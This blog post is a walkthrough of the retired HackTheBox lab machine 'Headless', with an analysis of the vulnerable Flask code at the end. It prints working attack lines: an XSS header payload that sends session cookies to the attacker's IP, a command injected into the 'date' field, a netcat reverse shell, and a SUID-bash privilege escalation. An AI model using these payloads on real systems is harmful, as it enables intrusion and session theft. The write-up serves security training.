---
layout: post
title: "Headless - HackTheBox"
date: 2026-08-12
description: "Full walkthrough of Headless (HTB): XSS via unsanitized headers, cookie theft, and command injection on the dashboard that leads to a reverse shell and root via a relative-path privilege escalation."
difficulty: easy
status: Retired
categories: [HackTheBox]
tags:
  - htb
  - writeup
  - web
  - xss
  - command-injection
  - sudo-abuse
---

### Tools

**Nmap**[^1]
**Whatweb**[^2]
**Gobuster**[^3]
**Caido**[^4]
**Netcat (nc)**[^5]

---

As always, the first thing I do is run an **nmap** port scan to see which ports are open on the machine

```bash
sudo nmap -sS -p- --open --min-rate 5000 -n -vvv -Pn -oG allPorts 10.129.39.176
```

![Port scan](/assets/headless/Image1.png)

Now that we know which ports are open, let's run a more exhaustive scan against those same ports

```bash
sudo nmap -sCV -p22,5000 -oN portsVersion 10.129.39.176
```

```java
# Nmap 7.95 scan initiated Wed Dec 17 17:25:08 2025 as: /usr/lib/nmap/nmap -sCV -p22,5000 -oN portsVersion 10.129.39.176
Nmap scan report for 10.129.39.176 (10.129.39.176)
Host is up (0.079s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 90:02:94:28:3d:ab:22:74:df:0e:a3:b2:0f:2b:c6:17 (ECDSA)
|_  256 2e:b9:08:24:02:1b:60:94:60:b3:84:a9:9e:1a:60:ca (ED25519)
5000/tcp open  http    Werkzeug httpd 2.2.2 (Python 3.11.2)
|_http-title: Under Construction
|_http-server-header: Werkzeug/2.2.2 Python/3.11.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Dec 17 17:25:18 2025 -- 1 IP address (1 host up) scanned in 9.73 seconds
```

The thing that caught my attention the most is the web service running on port **5000**, since that's not very common (HTTP is usually hosted on port 80). So now let's use **whatweb** to find out which technologies it's using

```bash
whatweb http://10.129.39.176
```

```bash
http://10.129.39.176:5000 [200 OK] Cookies[is_admin], Country[RESERVED][ZZ], HTML5, HTTPServer[Werkzeug/2.2.2 Python/3.11.2], IP[10.129.39.176], Python[3.11.2], Script, Title[Under Construction], Werkzeug[2.2.2]
```

Nothing interesting here, or at least nothing we can use, so let's fuzz for directories

```bash
gobuster dir -u http://10.129.39.176:5000 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 200 -o fuzzing.txt
```

![Directory fuzzing](/assets/headless/Image2.png)

We only found two directories: **support** and **dashboard**. The latter returns a **500 (Internal Server Error)**, probably because we don't have permission to access it. In the meantime, let's take a look at the page in firefox

![Main page](/assets/headless/Image3.png)

At first glance it's a welcome message, but what catches my attention is the **For questions** button

![For questions](/assets/headless/Image4.png)

It redirects us to a form for contacting support. The first thing that comes to mind is trying an **XSS (Cross-Site Scripting)** in the **Message** field with a classic payload

```js
<script>alert(1)</script>
```

![XSS attempt](/assets/headless/Image5.png)

It seems to have some kind of **XSS** detection; we'll see how it works later. The important thing is to check if we can modify a header to sneak an **XSS** through that way

<video class="embed-video file" controls>
  <source src="/assets/headless/Video1.mp4" type="video/mp4">
  Your browser doesn't support HTML5 video.
</video>

Since we saw that we can indeed modify headers, let's try to steal the session cookie of the user who receives the report using the following payload

```js
<script>var img=new Image(); img.src="http://10.10.15.212:666/?cookie="+btoa(document.cookie);</script>
```

<video class="embed-video file" controls>
  <source src="/assets/headless/Video2.mp4" type="video/mp4">
  Your browser doesn't support HTML5 video.
</video>

Once we have a valid cookie, we can use it to access **/dashboard**, which, as we remember, returned a **500 (Internal Server Error)**

<video class="embed-video file" controls>
  <source src="/assets/headless/Video3.mp4" type="video/mp4">
  Your browser doesn't support HTML5 video.
</video>

What catches my attention the most is the **Generate Report** button

![Dashboard](/assets/headless/Image6.png)

```python
POST /dashboard HTTP/1.1
Host: 10.129.39.176:5000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
Origin: http://10.129.39.176:5000
DNT: 1
Sec-GPC: 1
Connection: keep-alive
Referer: http://10.129.39.176:5000/dashboard
Cookie: is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0
Upgrade-Insecure-Requests: 1
Priority: u=0, i

date=2023-09-15
```

We could try to inject commands into the request body by adding a `;`

```python
POST /dashboard HTTP/1.1
Host: 10.129.39.176:5000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
Origin: http://10.129.39.176:5000
DNT: 1
Sec-GPC: 1
Connection: keep-alive
Referer: http://10.129.39.176:5000/dashboard
Cookie: is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0
Upgrade-Insecure-Requests: 1
Priority: u=0, i

date=2023-09-15; id
```

![Command injection](/assets/headless/Image7.png)

Now let's send ourselves a reverse shell with **netcat (nc)**

```bash
nc -e /bin/bash 10.10.15.212 666
```

<video class="embed-video file" controls>
  <source src="/assets/headless/Video4.mp4" type="video/mp4">
  Your browser doesn't support HTML5 video.
</video>

We only have the privilege escalation left. First, let's run `sudo -l` to see which commands we can execute as root or as other users

```bash
Matching Defaults entries for dvir on headless:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User dvir may run the following commands on headless:
    (ALL) NOPASSWD: /usr/bin/syscheck
```

Obviously, the most interesting thing is the `/usr/bin/syscheck` script, which we can run as any user. First we have to inspect it to understand how it works

```bash
#!/bin/bash

# User verification
if [ "$EUID" -ne 0 ]; then
  exit 1
fi

# Last kernel modification
last_modified_time=$(/usr/bin/find /boot -name 'vmlinuz*' -exec stat -c %Y {} + | /usr/bin/sort -n | /usr/bin/tail -n 1)
formatted_time=$(/usr/bin/date -d "@$last_modified_time" +"%d/%m/%Y %H:%M")
/usr/bin/echo "Last Kernel Modification Time: $formatted_time"

# Disk space
disk_space=$(/usr/bin/df -h / | /usr/bin/awk 'NR==2 {print $4}')
/usr/bin/echo "Available disk space: $disk_space"

# Load average
load_average=$(/usr/bin/uptime | /usr/bin/awk -F'load average:' '{print $2}')
/usr/bin/echo "System load average: $load_average"

# Starts a database service in case it's not active
if ! /usr/bin/pgrep -x "initdb.sh" &>/dev/null; then
  /usr/bin/echo "Database service is not running. Starting it..."
  ./initdb.sh 2>/dev/null
else
  /usr/bin/echo "Database service is running."
fi
```

First of all, we can take advantage of the `initdb.sh` call. Since it's executed relatively (`./initdb.sh`), we can create our own file with the same name but with our own instructions. For example, we can make it assign **SUID permissions** to `/bin/bash` so we can spawn a root shell with `/bin/bash -p`

<video class="embed-video file" controls>
  <source src="/assets/headless/Video5.mp4" type="video/mp4">
  Your browser doesn't support HTML5 video.
</video>

And that's it, with this we would have the Headless machine done

---

### Extras

After getting root, I went through the web app's scripts (there are two). In this case, `app.py` contains what appears to be an **XSS** detector in the `support` function, but in reality it's just a logical condition, since it neither prevents nor detects a vulnerability; it only decides whether a report is stored or not

```python
if ("<" in message and ">" in message) or ("{{" in message and "}}" in message):
```

In a nutshell:

- If the message contains "**HTML**" (**<>**)
- or contains **jinja / SSTI** ({% raw %}**{{}}**{% endraw %})

Then it activates the "**hack attempt**" mode.

This leads me to the next point: why can we inject **XSS**?

Not because the `if` allows it, but because after the `if`, the code generates **HTML** using attacker-controlled data without "**urlencoding**" it

```python
formatted_info += f"<strong>{key}:</strong> {value}<br>"
```

- `value` comes from the user
    - Headers (**User-Agent**, **Referer**, etc.)
- It's inserted directly into the HTML
- It isn't escaped
- The browser interprets it as code

In conclusion, the **XSS** originates in the `format_request_info` function, where HTML is concatenated manually using user-controlled values without applying any kind of escaping, **allowing the execution of arbitrary JavaScript**.

```python
def format_request_info(info):
    formatted_info = ''
    for key, value in info.items():
        formatted_info += f"<strong>{key}:</strong> {value}<br>"
    return formatted_info
```

Moving on to the next vulnerability, what I found next is where the **RCE (Remote Command Execution)** happens

```python
script_output = os.popen(f'bash report.sh {date}').read()
```

But why is this an **RCE (Remote Command Execution)**?

Because the attacker controls (totally or partially) a command, and that command is executed on the system without validation / sanitization

```python
  if request.method == 'POST':
        date = request.form.get('date')
        if date:
            script_output = os.popen(f'bash report.sh {date}').read()
```

Since `date` comes from the user, the attacker can send any string

```bash
bash report.sh {date}; id
```

In conclusion, this vulnerability exists on the `/dashboard` endpoint, where the `date` parameter is concatenated directly into a system command executed with `os.popen`, allowing the injection of arbitrary commands.

---

### Lab

[**Headless**](https://www.hackthebox.com/machines/headless)

[^1]:**Nmap** Manual [Link](https://nmap.org/man/es/)
[^2]:**Whatweb** Github [Link](https://github.com/urbanadventurer/WhatWeb)
[^3]:**Gobuster** Github [Link](https://github.com/OJ/gobuster)
[^4]:**Caido** Tutorials [Link](https://docs.caido.io/tutorials/)
[^5]:**Netcat (nc)** Manual [Link](https://nmap.org/book/ncat-man.html)
